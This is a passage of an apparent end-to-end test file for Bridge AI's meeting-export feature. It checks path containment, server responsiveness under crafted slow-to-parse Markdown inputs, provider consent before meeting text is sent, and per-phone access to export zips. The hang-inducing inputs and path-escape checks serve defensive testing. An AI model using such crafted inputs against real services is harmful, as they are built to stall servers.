      const j = await ended((await job({ ids: [E.id], format: 'md', parts: { pictures: true, videos: true } })).id)
      let leaked = []
      if (j?.state === 'done') {
        const z = await unzip(path.join(notes, j.name))
        leaked = Object.entries(z).filter(([, x]) => x.data.includes('OUTSIDE-THE-MEETING-SECRET')).map(([n]) => n)
        fs.rmSync(path.join(notes, j.name))
      }
      ok(j?.state === 'done' && !leaked.length, "a picture or video its meeting.json or videos.json names outside the meeting's folder (../, a path elsewhere, a link out) isn't in the zip", { state: j?.state, error: j?.error, leaked })
      ok(/Crafted files: a video of it isn't where Bridge AI keeps it, so it isn't in the zip\./.test((j?.notes || []).join(' ')), 'and a video left out is said', j?.notes)
      await api('/meetings/bulk', { ids: [E.id], action: 'archive' })
    })
    await part('a document of "![" lines', async () => {
      // Its pictures are looked for in a time its length takes, not its length squared: the server
      // goes on answering while it's written.
      const R = await made('Long notes', 1, { said: [['you', 1, 'Notes follow.']], mine: '![\n'.repeat(60000) })
      const j0 = await job({ ids: [R.id], format: 'md', parts: { summary: false, transcript: false, pictures: false, videos: false } })
      let most = 0
      for (let s = 0; s < 400; s++) {
        const t = Date.now()
        const x = await api(`/meetings/export/${j0.id}`)
        most = Math.max(most, Date.now() - t)
        if (x.state !== 'running') break
        await sleep(50)
      }
      const j = await ended(j0.id)
      ok(j?.state === 'done' && most < 1000, `the server goes on answering while it's written (the longest wait ${most} ms)`, { most, state: j?.state })
      if (j?.name) fs.rmSync(path.join(notes, j.name), { force: true })
      await api('/meetings/bulk', { ids: [R.id], action: 'archive' })
    })
    await part('long meetings, the server answering', async () => {
      // Sixteen meetings of 2,000 lines each planned, one of 20,000 made a PDF, and its 6,000 notes
      // a Word file: each meeting read in a turn of its own, the PDF's pages and the Word file made in
      // workers; the server answers meanwhile.
      const lines = (n) => `${Array.from({ length: n }, (_, i) => JSON.stringify({ src: i % 2 ? 'you' : 'them', t0: i * 3, t1: i * 3 + 2, text: `Line ${i}: the plan and the budget for March, and who does what next.`, engine: 'test' })).join('\n')}\n`
      const held = async (fn) => {
        let most = 0
        let done = false
        const watch = (async () => { while (!done) { const t = Date.now(); await fetch(`${kit.url}/api/health`).catch(() => {}); most = Math.max(most, Date.now() - t); await sleep(20) } })()
        const r = await fn().catch((e) => ({ error: e.message }))
        done = true
        await watch
        return { r, most }
      }
      const L = []
      for (let k = 0; k < 16; k++) { const m = await made(`Long meeting ${k + 1}`, 1); fs.appendFileSync(path.join(dirOf(m.id), 'transcript.jsonl'), lines(2000)); L.push(m) }
      // (Against two of them planned on this computer now, so a slower one is no excuse and no
      // failure: sixteen read in turns hold the server no longer than two do, all at once, about.)
      const two = await held(() => api('/meetings/export/plan', { ids: L.slice(0, 2).map((m) => m.id) }))
      const most = Math.max(60, 3 * two.most)
      // (Over it once, it's asked again: a busy computer holds one answer up now and then; a server
      // that's held by the reading is held every time.)
      let pl = await held(() => api('/meetings/export/plan', { ids: L.map((m) => m.id) }))
      for (let k = 0; k < 2 && pl.most > most; k++) pl = await held(() => api('/meetings/export/plan', { ids: L.map((m) => m.id) }))
      ok(pl.r.meetings?.length === 16 && pl.most <= most, `planning sixteen long meetings, the server goes on answering (the longest wait ${pl.most} ms; two of them: ${two.most} ms)`, { most: pl.most, two: two.most, limit: most, error: pl.r.error })
      const big = await made('Longest meeting', 1)
      fs.appendFileSync(path.join(dirOf(big.id), 'transcript.jsonl'), lines(20000))
      // (Against the same as Markdown, made on this computer now: the same reading in a turn of the
      // server's, without the pages. Laid out in the worker they add next to nothing; on the server's
      // own thread, the best part of a second. A slower computer is no excuse and no failure.)
      const asMd = async (parts) => { const r = await held(async () => ended((await job({ ids: [big.id], format: 'md', parts })).id, 120000)); if (r.r?.name) fs.rmSync(path.join(notes, r.r.name), { force: true }); return r.most }
      const transcriptOnly = { summary: false, notes: false, pictures: false, videos: false }
      const mdMost = await asMd(transcriptOnly)
      const pj = await held(async () => ended((await job({ ids: [big.id], format: 'pdf', parts: transcriptOnly })).id, 120000))
      ok(pj.r?.state === 'done' && pj.most <= Math.max(200, 3 * mdMost), `a PDF of a 20,000-line transcript is made while the server goes on answering (the longest wait ${pj.most} ms; as Markdown: ${mdMost} ms)`, { most: pj.most, md: mdMost, state: pj.r?.state, error: pj.r?.error })
      if (pj.r?.name) {
        const z = await unzip(path.join(notes, pj.r.name))
        const pdf = Object.entries(z).find(([n]) => n.endsWith('Transcript.pdf'))?.[1]?.data
        ok(pdf?.subarray(0, 5).toString('latin1') === '%PDF-' && pdf.length > 100e3, 'and the PDF is whole', pdf?.length)
        fs.rmSync(path.join(notes, pj.r.name), { force: true })
      }
      // And as Word, its notes beside it (each made in a Word worker: meetsmart.js docxFile).
      fs.writeFileSync(path.join(dirOf(big.id), 'notes.md'), Array.from({ length: 6000 }, (_, i) => `- a note about item ${i}, with **bold** and a [link](https://example.com/${i})`).join('\n'))
      const notesOnly = { summary: false, notes: true, transcript: false, pictures: false, videos: false }
      const notesMd = await asMd(notesOnly)
      const wj = await held(async () => ended((await job({ ids: [big.id], format: 'docx', parts: notesOnly })).id, 120000))
      ok(wj.r?.state === 'done' && wj.most <= Math.max(200, 3 * notesMd), `a Word file of 6,000 notes is made while the server goes on answering (the longest wait ${wj.most} ms; as Markdown: ${notesMd} ms)`, { most: wj.most, md: notesMd, state: wj.r?.state, error: wj.r?.error })
      if (wj.r?.name) fs.rmSync(path.join(notes, wj.r.name), { force: true })
      // Notes made to be slow to read as Markdown ("*a" fifty thousand times: marked takes over a
      // second): read in the worker too.
      fs.writeFileSync(path.join(dirOf(big.id), 'notes.md'), '*a'.repeat(50000))
      const sj = await held(async () => ended((await job({ ids: [big.id], format: 'docx', parts: { summary: false, notes: true, transcript: false, pictures: false, videos: false } })).id, 120000))
      ok(sj.r?.state === 'done' && sj.most < 200, `notes made to be slow to read: their Word file is made while the server goes on answering (the longest wait ${sj.most} ms)`, { most: sj.most, state: sj.r?.state, error: sj.r?.error })
      if (sj.r?.name) fs.rmSync(path.join(notes, sj.r.name), { force: true })
      await api('/meetings/bulk', { ids: [...L, big].map((m) => m.id), action: 'archive' })
    })
    await part('a combined summary of other meetings', async () => {
      const many = (q) => api(`/meetings/many/smart?${new URLSearchParams(q)}`)
      const written = (q) => until(async () => { const v = await many(q); return v.markdown && !v.working ? v : null }, 60000, 200)
      const combinedText = async (j) => { const z = await unzip(path.join(notes, j.name)); const n = Object.keys(z).find((x) => /^00 Combined summary/.test(x)); return n ? (n.endsWith('.docx') ? await docxText(z[n].data) : z[n].data.toString('utf8')) : '' }
      // One you changed, then a meeting moved out of the folder: it's of other meetings now.
      const C1 = await made('Client sync', 4, { said: [['you', 1, 'Client sync on the launch plan.']], summary: '## Summary\n- The launch plan.\n' })
      const C2 = await made('Client demo', 3, { said: [['you', 1, 'Client demo of the beta.']], summary: '## Summary\n- The beta demo.\n' })
      const Q = await made('Internal margin floor', 2, { said: [['you', 1, 'Our floor is INTERNAL-MARGIN-FLOOR percent.']], summary: '## Summary\n- INTERNAL-MARGIN-FLOOR.\n' })
      await api('/meetings/bulk', { ids: [C1.id, C2.id, Q.id], action: 'folder', folder: 'Client' })
      await api('/meetings/many/smart', { folder: 'Client' })
      const v = await written({ folder: 'Client' })
      ok(/Internal margin floor/.test(v?.markdown || ''), 'setup: the folder\'s combined summary names all three', (v?.markdown || '').slice(0, 300))
      await api('/meetings/many/smart', { folder: 'Client', markdown: `${v.markdown}\n\nA line of my own.\n` }, 'PUT')
      await api(`/meetings/${Q.id}`, { folder: 'Internal' }, 'PATCH')
      const pl = await api('/meetings/export/plan', { folder: 'Client' })
      ok(pl.combined?.smart === false && pl.combined?.edited === true && pl.combined?.write === false, 'the plan: the combined summary you changed is of other meetings now, so not used, and not written over', pl.combined)
      const pv = await api('/meetings/export/combined?folder=Client')
      ok(!/Internal margin floor|A line of my own/.test(pv.markdown) && pv.smart === false && pv.edited === true, 'its Preview: each meeting\'s summary, not the one of other meetings', { smart: pv.smart, edited: pv.edited, md: pv.markdown.slice(0, 300) })
      const j = await ended((await job({ folder: 'Client', format: 'docx', parts: { videos: false } })).id)
      const t = j?.state === 'done' ? await combinedText(j) : ''
      ok(j?.state === 'done' && /Client sync/.test(t) && !/Internal margin floor|INTERNAL-MARGIN-FLOOR|A line of my own/.test(t), "the zip's combined summary is of the meetings in it: none that has left the folder", { state: j?.state, text: t.slice(0, 500) })
      ok(/The combined summary you changed is of other meetings, or they've changed since, so each meeting's summary is in it instead\./.test((j?.notes || []).join(' ')), 'and that is said', j?.notes)
      if (j?.name) fs.rmSync(path.join(notes, j.name), { force: true })
      // Not changed by you, and the model can't be reached to write it again: each one's summary,
      // as said (not the one of other meetings).
      const P1 = await made('Partner call', 4, { said: [['you', 1, 'Partner call about pricing.']], summary: '## Summary\n- Pricing.\n' })
      const P2 = await made('Partner follow-up', 3, { said: [['you', 1, 'Partner follow-up.']], summary: '## Summary\n- Follow-up.\n' })
      const P3 = await made('Partner internal', 2, { said: [['you', 1, 'PARTNER-INTERNAL-ONLY numbers.']], summary: '## Summary\n- PARTNER-INTERNAL-ONLY.\n' })
      await api('/meetings/bulk', { ids: [P1.id, P2.id, P3.id], action: 'folder', folder: 'Partner' })
      await api('/meetings/many/smart', { folder: 'Partner' })
      ok(/Partner internal/.test((await written({ folder: 'Partner' }))?.markdown || ''), 'setup: the Partner folder\'s combined summary names all three')
      await api(`/meetings/${P3.id}`, { folder: 'Internal' }, 'PATCH')
      ok((await many({ folder: 'Partner' })).stale === true, 'a meeting moved out: the folder\'s combined summary is out of date')
      await api('/providers/openai', { values: { OPENAI_API_KEY: 'sk-test', OPENAI_BASE_URL: 'http://127.0.0.1:9/v1' } }, 'PUT')
      const k = await ended((await job({ folder: 'Partner', format: 'md', parts: { videos: false } })).id)
      await api('/providers/openai', { values: { OPENAI_API_KEY: 'sk-test', OPENAI_BASE_URL: `${model.url}/v1` } }, 'PUT')
      const u = k?.state === 'done' ? await combinedText(k) : ''
      ok(k?.state === 'done' && /Partner call/.test(u) && !/Partner internal|PARTNER-INTERNAL-ONLY/.test(u), 'no model to write it again: the combined summary in the zip is each one\'s, of the meetings in it', { state: k?.state, text: u.slice(0, 500) })
      ok(/The combined summary couldn't be written by AI \(.+\), so each meeting's summary is in it instead\./.test((k?.notes || []).join(' ')), 'as its note says', k?.notes)
      if (k?.name) fs.rmSync(path.join(notes, k.name), { force: true })
      await api('/meetings/bulk', { ids: [C1.id, C2.id, Q.id, P1.id, P2.id, P3.id], action: 'archive' })
    })

    // ---------- A folder ----------
    await part('folder', async () => {
      await api('/meetings/bulk', { ids: WS.map((w) => w.id), action: 'folder', folder: 'Workshop' })
      const pl = await api('/meetings/export/plan', { folder: 'Workshop' })
      ok(pl.name === `Workshop (${dates}).zip` && pl.meetings.length === 3, 'a folder\'s: its meetings, named by the folder', pl.name)
      await api('/meetings/many/smart', { folder: 'Workshop' })
      const before = await until(async () => { const v = await api('/meetings/many/smart?folder=Workshop').catch(() => ({})); return v.markdown && !v.working ? v : null }, 60000, 200)
      const r = await api('/meetings/folders/rename', { from: 'Workshop', to: 'Design workshop' })
      const list = (await api('/meetings')).meetings
      ok(r.n === 3 && WS.every((w) => list.find((m) => m.id === w.id)?.folder === 'Design workshop'), 'renamed: every meeting in it moves with it', r)
      const after = await api(`/meetings/many/smart?${new URLSearchParams({ folder: 'Design workshop' })}`).catch(() => ({}))
      const ep = await api('/meetings/export/plan', { folder: 'Design workshop' })
      ok(!!before?.markdown && after.markdown && !after.stale && ep.combined?.smart === true && !(await api('/meetings/many/smart?folder=Workshop').catch(() => ({}))).markdown, 'and its combined summary goes with it: kept by the new name, up to date, in its export', { before: !!before?.markdown, after: { has: !!after.markdown, stale: after.stale }, plan: ep.combined })
      const none = await err('/meetings/export/plan', { folder: 'Nothing here' })
      ok(none?.status === 404 && /No meetings are in "Nothing here"/.test(none.message), 'a folder with nothing in it: said', none?.message)
    })

    // ---------- For a phone ----------
    await part('for a phone', async () => {
      const j = await ended((await job({ folder: 'Design workshop', parts: { videos: false }, to: 'phone' })).id)
      ok(j?.state === 'done' && !zipsIn().length && fs.readdirSync(path.join(cache, j.id)).join() === j.name, 'for a phone: made in the cache, not the notes folder', { j, zips: zipsIn() })
      const r = await fetch(`${kit.url}/api/meetings/export/${j.id}/file`)
      const buf = Buffer.from(await r.arrayBuffer())
      ok(r.ok && r.headers.get('content-type') === 'application/zip' && buf.subarray(0, 4).toString('latin1') === 'PK\x03\x04' && buf.length === j.bytes, 'and taken from there whole', { status: r.status, size: buf.length })
      fs.rmSync(path.join(cache, j.id), { recursive: true, force: true }) // (kept a day for the phone, else)
    })
    // From a phone (a Node phone through the relay, as the phone page asks): what's written first by
    // AI goes only to providers that phone allowed, asked about for every meeting written (by Meeting
    // notes' setting, as each is written; not the first one's own pick); and a zip made for one phone
    // is that phone's.
    await part('from a phone: each provider asked, the zip its own', async () => {
      ok(!!(await until(async () => (await api('/relay')).online, 20000)), 'setup: Studio is connected to its relay')
      const ollama = await startLocalModel('meetings-export-zip', 'ollama', [{ name: 'llama3.2:3b', context: 131072, loaded: 8192, params: '3.2B' }])
      const pair = async (name) => {
        const ph = await linkAs(relay.url, { code: (await api('/relay/pair', {})).pairing.code, name, about: { name } })
        const d = await until(async () => (await api('/relay')).devices.find((x) => x.name === name && x.kind !== 'computer'), 10000, 200)
        if (d) await kit.you(`/relay/devices/${d.id}/keep`, {})
        return ph
      }
      let one = null
      let two = null
      try {
        await api('/providers/ollama', { values: { OLLAMA_HOST: ollama.url } }, 'PUT')
        // Meeting notes set to OpenAI, which this phone hasn't allowed. A's notes were once written on
        // this computer (Ollama, picked for it); B's never. What's written first goes by the setting,
        // for every one of them: OpenAI, so the phone is asked first (not let through by A's pick).
        const A = await made('Phone standup', 2, { said: [['you', 1, 'Standup line.']] })
        const B = await made('Board prep', 1, { said: [['you', 1, 'CONFIDENTIAL-BOARD-NUMBERS for the board.']] })
        await api(`/meetings/${A.id}/summary`, { model: 'ollama:llama3.2:3b' })
        await until(async () => !(await api(`/meetings/${A.id}`)).summarizing, 30000, 200)
        ok(JSON.parse(fs.readFileSync(path.join(dirOf(A.id), 'meeting.json'), 'utf8')).summaryModelPick === 'ollama:llama3.2:3b', 'setup: A has Ollama picked for its notes')
        await api('/meetings/bulk', { ids: [A.id, B.id], action: 'folder', folder: 'Team' })
        for (const id of [A.id, B.id]) fs.rmSync(path.join(dirOf(id), 'smart.json'), { force: true })
        one = await pair('Pocket one')
        const ask = (m, u, body, o) => one.request(m, u, body, o)
        const sent = () => model.asked(/CONFIDENTIAL-BOARD-NUMBERS/).length
        const s0 = sent()
        const ex = await ask('POST', '/api/meetings/export', { ids: [A.id, B.id], format: 'md', to: 'phone', parts: { combined: false, videos: false, sound: false } })
        if (ex.status === 200 && ex.json?.id) await ended(ex.json.id)
        await sleep(300)
        ok(ex.status === 409 && sent() === s0, "an export from a phone of A (picked Ollama once) then B: held for OpenAI's OK before anything is written, B's words not sent", { status: ex.status, json: ex.json, sentToOpenAI: sent() - s0 })
        const mm = await ask('POST', '/api/meetings/many/smart', { ids: [A.id, B.id] })
        await until(async () => !(await api(`/meetings/many/smart?ids=${A.id},${B.id}`).catch((e) => e.j || {})).working, 30000, 200)
        await sleep(300)
        ok(mm.status === 409 && sent() === s0, 'their combined summary from a phone: held the same way', { status: mm.status, json: mm.json, sentToOpenAI: sent() - s0 })
        // Nothing to write (no summaries in it): made, and only for the phone that asked.
        const mine = await ask('POST', '/api/meetings/export', { ids: [A.id], format: 'md', to: 'phone', parts: { summary: false, combined: false, videos: false, sound: false } })
        const mj = mine.status === 200 && await ended(mine.json.id)
        ok(mj?.state === 'done', 'setup: a zip made for Pocket one', { status: mine.status, json: mine.json, mj })
        if (mj?.state === 'done') {
          two = await pair('Pocket two')
          const theirs = await two.request('GET', `/api/meetings/export/${mj.id}/file`, null, { bytes: true })
          const own = await ask('GET', `/api/meetings/export/${mj.id}/file`, null, { bytes: true })
          const head = own.bytes ? Buffer.from(own.bytes).subarray(0, 4).toString('latin1') : ''
          ok(theirs.status === 403 && theirs.json?.code === 'notYours' && own.status === 200 && head === 'PK\u0003\u0004', 'the zip goes only to the phone that asked: another of your phones is refused', { theirs: { status: theirs.status, json: theirs.json }, own: { status: own.status, head } })
          // Its progress and Cancel, the same: the phone that started it, and this computer.
          const peek = await two.request('GET', `/api/meetings/export/${mj.id}`)
          const stop = await two.request('POST', `/api/meetings/export/${mj.id}/cancel`, {})
          const ownPeek = await ask('GET', `/api/meetings/export/${mj.id}`)
          const herePeek = await api(`/meetings/export/${mj.id}`).catch((e) => ({ status: e.status }))
          ok(peek.status === 403 && peek.json?.code === 'notYours' && stop.status === 403 && ownPeek.status === 200 && ownPeek.json?.state === 'done' && herePeek.state === 'done', "another phone can't see how it went or cancel it; the one that started it and this computer can", { peek: peek.status, stop: stop.status, own: ownPeek.status, here: herePeek.state || herePeek.status })
          fs.rmSync(path.join(cache, mj.id), { recursive: true, force: true })
        }
        // One made on this computer for a phone is this computer's: no phone takes it by its id.
        const hj = await ended((await job({ ids: [A.id], format: 'md', to: 'phone', parts: { summary: false, combined: false, videos: false, sound: false } })).id)
        if (hj?.state === 'done') {
          const by1 = await ask('GET', `/api/meetings/export/${hj.id}/file`, null, { bytes: true })
          const by1s = await ask('GET', `/api/meetings/export/${hj.id}`)
          const here = await fetch(`${kit.url}/api/meetings/export/${hj.id}/file`)
          await here.arrayBuffer()
          ok(by1.status === 403 && by1.json?.code === 'notYours' && by1s.status === 403 && here.status === 200, "a zip this computer made (even one for a phone) isn't any phone's to take, or to look at", { file: by1.status, status: by1s.status, here: here.status })
          fs.rmSync(path.join(cache, hj.id), { recursive: true, force: true })
        } else ok(false, 'setup: a zip made on this computer for a phone', hj)
        await api('/meetings/bulk', { ids: [A.id, B.id], action: 'archive' })
      } finally {
        one?.close?.()
        two?.close?.()
        await api('/providers/ollama', null, 'DELETE').catch(() => {})
        await ollama.stop()
      }
    })

    // ---------- zip64 ----------
    await part('zip64', async () => {
      process.env.BRIDGE_FIX_DRYRUN = '1'
      process.env.BRIDGE_TEST_ZIP64 = '1'
      const { zipTo } = await import(`${path.join(ROOT, 'server', 'zipout.js')}?zip64`)
      const f = path.join(kit.home, 'z64.zip')
      const big = path.join(kit.home, 'big.bin')
      fs.writeFileSync(big, crypto.randomBytes(3 * 1024 * 1024 + 7))
      const z = await zipTo(f)
      await z.add('00 Combined summary.md', '# Design workshop\n\n'.repeat(200))
      await z.addFile('2026-12-08 Design workshop – day 1/Screen video.mp4', big)
      await z.finish()
      const back = await unzip(f)
      const m = await methods(f)
      let unzipOk = null
      try { unzipOk = /No errors detected/.test(execFileSync('unzip', ['-t', f], { encoding: 'utf8' })) } catch (e) { unzipOk = e.code === 'ENOENT' ? 'no unzip' : false }
      ok(sha(back['2026-12-08 Design workshop – day 1/Screen video.mp4'].data) === sha(fs.readFileSync(big)) && m['00 Combined summary.md'] === 8 && m['2026-12-08 Design workshop – day 1/Screen video.mp4'] === 0 && unzipOk !== false && fs.readFileSync(f).includes(Buffer.from([0x50, 0x4b, 0x06, 0x06])),
        'zip64, as a zip past 4 GB is written: read back whole by JSZip, zip.js and unzip', { methods: m, unzipOk })
    })

    // ---------- Another Bridge AI: what's left behind, and a day's keeping ----------
    await part('left behind, kept a while', async () => {
      let k2 = null
      try {
        k2 = await startKit('meetings-export-zip-2', {
          env: ({ data }) => {
            const home = path.join(path.dirname(data), 'home')
            const n2 = path.join(home, 'Meeting notes')
            const c = JSON.parse(fs.readFileSync(path.join(data, 'config.json'), 'utf8'))
            fs.writeFileSync(path.join(data, 'config.json'), JSON.stringify({ ...c, meetings: { autoSummary: false, cleanup: false, nameSpeakers: false, folder: n2 } }))
            // Bridge AI closed in the middle of two: a zip half-written beside where it went (named with
            // this install's id), and a job's work in the cache. Both new (a minute old). And beside
            // them, as in a notes folder another computer writes to too: another install's, being
            // written now, and another's left a day ago.
            fs.mkdirSync(n2, { recursive: true })
            fs.mkdirSync(path.join(data, 'cache'), { recursive: true })
            fs.writeFileSync(path.join(data, 'cache', 'meetexport.id'), 'aaaaaaaaaaaa')
            fs.writeFileSync(path.join(n2, '.bridge-export-aaaaaaaaaaaa-abc123.zip.part'), 'half')
            fs.writeFileSync(path.join(data, 'cache', 'meetexport-parts.json'), JSON.stringify([path.join(n2, '.bridge-export-aaaaaaaaaaaa-abc123.zip.part')]))
            fs.writeFileSync(path.join(n2, '.bridge-export-bbbbbbbbbbbb-def456.zip.part'), 'theirs, being written')
            fs.writeFileSync(path.join(n2, '.bridge-export-cccccccccccc-0123ab.zip.part'), 'theirs, left')
            const long = new Date(Date.now() - 2 * DAY)
            fs.utimesSync(path.join(n2, '.bridge-export-cccccccccccc-0123ab.zip.part'), long, long)
            fs.mkdirSync(path.join(data, 'cache', 'meetexport', 'abc123'), { recursive: true })
            fs.writeFileSync(path.join(data, 'cache', 'meetexport', 'abc123', 'Design workshop.zip'), 'half')
            return { BRIDGE_TEST_EXPORT_KEEP_MS: '3000' }
          },
        })
        const n2 = path.join(k2.home, 'Meeting notes')
        const theirs = (f) => f.includes('bbbbbbbbbbbb') || f.includes('cccccccccccc')
        const left2 = () => [...fs.readdirSync(n2).filter((f) => f.startsWith('.bridge-export') && !theirs(f)), ...(fs.existsSync(path.join(k2.data, 'cache', 'meetexport')) ? fs.readdirSync(path.join(k2.data, 'cache', 'meetexport')) : [])]
        const gone = await until(() => !left2().length, 10000, 200)
        ok(!!gone, 'what an export left when Bridge AI closed is gone as it opens again', left2())
        // (By its own list of what it started: the notes folder isn't looked into as it opens. It's in
        // Documents to start with, which macOS asks about before anything is read there.)
        ok(fs.existsSync(path.join(n2, '.bridge-export-bbbbbbbbbbbb-def456.zip.part')) && fs.existsSync(path.join(n2, '.bridge-export-cccccccccccc-0123ab.zip.part')), "another computer's are left alone as it opens: the notes folder isn't looked into then")
        await k2.api('/setup', { name: 'Sam Tester' })
        const M = await k2.api('/meetings', { title: 'Kept a while', call: false })
        await k2.api(`/meetings/${M.id}/stop`, {})
        fs.appendFileSync(path.join(k2.data, 'meetings', M.id, 'transcript.jsonl'), `${JSON.stringify({ src: 'you', t0: 1, t1: 3, text: 'Hello.', engine: 'test' })}\n`)
        const j0 = await k2.api('/meetings/export', { ids: [M.id], format: 'md', to: 'phone', parts: { summary: false } })
        const j = await until(async () => { const x = await k2.api(`/meetings/export/${j0.id}`); return x.state !== 'running' && x }, 30000, 100)
        const first = await fetch(`${k2.url}/api/meetings/export/${j0.id}/file`)
        await first.arrayBuffer()
        await sleep(3500)
        const later = await fetch(`${k2.url}/api/meetings/export/${j0.id}/file`)
        ok(j?.state === 'done' && first.status === 200 && later.status === 404 && /isn't there any more/.test((await later.json().catch(() => ({}))).error || ''), "a finished export's zip is taken only while it's kept, then it isn't there any more", { state: j?.state, first: first.status, later: later.status })
        // Saved into the notes folder: another computer's left a day ago goes then, and the one it's
        // writing now stays.
        const s0 = await k2.api('/meetings/export', { ids: [M.id], format: 'md', parts: { summary: false } })
        const s1 = await until(async () => { const x = await k2.api(`/meetings/export/${s0.id}`); return x.state !== 'running' && x }, 30000, 100)
        ok(s1?.state === 'done' && !fs.existsSync(path.join(n2, '.bridge-export-cccccccccccc-0123ab.zip.part')) && fs.existsSync(path.join(n2, '.bridge-export-bbbbbbbbbbbb-def456.zip.part')) && !fs.readdirSync(n2).some((f) => f.startsWith('.bridge-export-aaaaaaaaaaaa')), "a zip saved into the notes folder: another computer's half-written one a day old goes then, the one it's writing now stays", { state: s1?.state, files: fs.readdirSync(n2) })
      } finally {
        await k2?.stop()
      }
    })
  }

  // ---------- The app ----------
  // As the server half left them, or fresh (WebKit's run): a model for Meeting notes, and the
  // workshop in no folder, to be offered one.
  await api('/providers/openai', { values: { OPENAI_API_KEY: 'sk-test', OPENAI_BASE_URL: `${model.url}/v1` } }, 'PUT')
  await api('/settings', { jobModels: { notes: ['openai:gpt-5'] } }, 'PATCH')
  await api('/meetings/bulk', { ids: WS.map((w) => w.id), action: 'folder', folder: null })
  for (const f of zipsIn()) fs.rmSync(path.join(notes, f), { force: true })
  // (One of them without its Smart Summary, and none across them: written first, and said.)
  fs.rmSync(path.join(dirOf(W3.id), 'smart.json'), { force: true })
  fs.rmSync(path.join(kit.data, 'meeting-smart'), { recursive: true, force: true })
  const { ctx, p, errors } = await page(b, kit.url, { store: { 'cc-rail-meetings': true }, before: noServiceWorker })
  const home = p.locator('.mt-home')
  const mrow = (title) => home.locator('.mt-row', { hasText: title }).first()
  const bar = home.locator('.mt-bulk')
  const dlg = p.locator('.mt-dialog .mt-x')
  const settle = (fn, ms = 8000) => until(async () => (await fn()) || null, ms, 100)
  const said = (re, ms = 60000) => settle(async () => { const x = await dlg.locator('.mt-x-said').innerText().catch(() => ''); return re.test(x) && x }, ms)
  const total = async () => (await dlg.locator('.mt-x-total b').innerText().catch(() => '')).trim()
  await part('the bar and the series', async () => {
    await p.locator('.rail-nav-btn', { hasText: 'Meetings' }).click()
    await p.waitForSelector('.mt-home .mt-row', { timeout: 15000 })
    await mrow(W3.title).locator('.mt-row-open').click({ button: 'right' })
    await p.locator('.ctx-menu button', { hasText: /^Select$/ }).click({ timeout: 4000 })
    await mrow(W1.title).locator('.mt-row-open').click({ modifiers: ['Shift'] })
    ok(!!(await settle(async () => /^3 meetings selected$/.test(await bar.locator('.mt-bulk-n').innerText().catch(() => '')))), 'three selected, a run with Shift-click')
    const buttons = (await bar.locator('.mt-bulk-acts button').allInnerTexts()).map((x) => x.trim())
    ok(buttons.join('|') === 'Export…|Move to a folder|Send to Chief of Staff|' && await bar.locator('.mt-bulk-folder').isVisible(), 'the bar: Export…, Move to a folder (not under ⋯), Send to Chief of Staff and ⋯', buttons)
    const offer = await bar.locator('.mt-bulk-series').innerText().catch(() => '')
    ok(/These look like one series: put them in a folder named "Design workshop"\?/.test(offer) && /Make the folder/.test(offer), 'a series offered a folder of its name', offer)
    await bar.locator('.mt-bulk-more').click()
    const more = await p.locator('.ctx-menu.mt-bulk-menu button').allInnerTexts()
    ok(more.includes('New folder from these…') && !more.includes('Move to a folder'), '⋯ has New folder from these…', more)
    await p.keyboard.press('Escape')
    await shot(p, `${tag}export-bar`)
    await bar.locator('.mt-bulk-series-yes').click()
    const inIt = await settle(async () => (await home.locator('.mt-places button[data-folder="Design workshop"]').count()) > 0 && (await api('/meetings')).meetings.filter((m) => m.folder === 'Design workshop').length === 3)
    ok(!!inIt, 'Make the folder: the three in "Design workshop", and its tab there')
  })
  await part('a folder\'s export', async () => {
    await home.locator('.mt-places button[data-folder="Design workshop"]').click()
    // The folder's row under the filters (the filters' row has only filters): what it holds, its
    // Combined summary and Export….
    const row = home.locator('.mt-folder-row')
    await row.waitFor({ timeout: 5000 })
    const rowText = (await row.innerText()).replace(/\s+/g, ' ').trim()
    const acts = (await row.locator('button').allInnerTexts()).map((x) => x.trim())
    ok(/^Design workshop ?· 3 meetings · \S/.test(rowText) && acts.join('|') === 'Combined summary|Export…' && !(await home.locator('.mt-places button', { hasText: 'Export' }).count()), 'a folder picked: its row says what it holds, with Combined summary and Export…; the filters\' row is only filters', { rowText, acts })
    await shot(p, `${tag}export-folder-tab`)
    await row.locator('.mt-folder-combined').click()
    const combined = await settle(async () => /^Combined summary|Smart Summary of Design workshop/.test(await p.locator('.mt-dialog header').innerText().catch(() => '')) && (await p.locator('.sm-many').count()) > 0)
    ok(!!combined, 'Combined summary opens the summary across its meetings', await p.locator('.mt-dialog header').innerText().catch(() => ''))
    await p.keyboard.press('Escape')
    await settle(async () => !(await p.locator('.sm-many').count()))
    await row.locator('.mt-folder-export').click({ timeout: 5000 })
    await dlg.waitFor({ timeout: 8000 })
    await dlg.locator('.mt-x-parts').waitFor({ timeout: 15000 })
    const head = await p.locator('.mt-dialog > header').innerText()
    const pkg = await dlg.locator('button[data-pkg][aria-checked="true"]').getAttribute('data-pkg')
    const fmt = await dlg.locator('button[data-format][aria-checked="true"]').getAttribute('data-format')
    ok(/^Export Design workshop/.test(head) && pkg === 'zip' && fmt === 'docx', 'the folder\'s tab › Export…: a zip with everything and Word, to start with', { head, pkg, fmt })
    const rows = await dlg.locator('.mt-x-row').evaluateAll((els) => els.map((e) => [e.dataset.part, e.querySelector('input').checked, e.querySelector('.mt-x-size')?.innerText.trim() || '']))
    ok(rows.map((r) => r[0]).join() === 'combined,summary,transcript,notes,pictures,videos,smaller,sound' && rows.filter((r) => r[1]).map((r) => r[0]).join() === 'combined,summary,transcript,notes,pictures,videos' && rows.filter((r) => r[0] !== 'smaller').every((r) => /\d+(\.\d+)? (KB|MB|GB)$/.test(r[2])),
      'each part a tick-box with its size: everything but the sound (and smaller videos) ticked', rows)
    const smart = await dlg.locator('.mt-x-smart').innerText().catch(() => '')
    ok(/written first, with gpt-5\./i.test(smart), 'what\'s written first by AI, and with which model, said before it starts', smart)
    const t0 = await total()
    await dlg.locator('.mt-x-row[data-part="videos"] input').uncheck()
    const t1 = await settle(async () => { const x = await total(); return x !== t0 && x })
    await dlg.locator('.mt-x-row[data-part="sound"] input').check()
    const t2 = await settle(async () => { const x = await total(); return x !== t1 && x })
    ok(!!t1 && !!t2 && /^About /.test(t0) && !(await dlg.locator('.mt-x-row[data-part="smaller"]').count()), 'the total as the ticks change: less without the videos (and no Smaller videos then), more with the sound', { t0, t1, t2 })
    await dlg.locator('.mt-x-row[data-part="videos"] input').check()
    await dlg.locator('.mt-x-row[data-part="sound"] input').uncheck()
    // (Its Markdown with a picture from elsewhere in it, as an edit or a model's answer could hold:
    // shown as the Smart Summary's own view shows one, never loaded.)
    const away = []
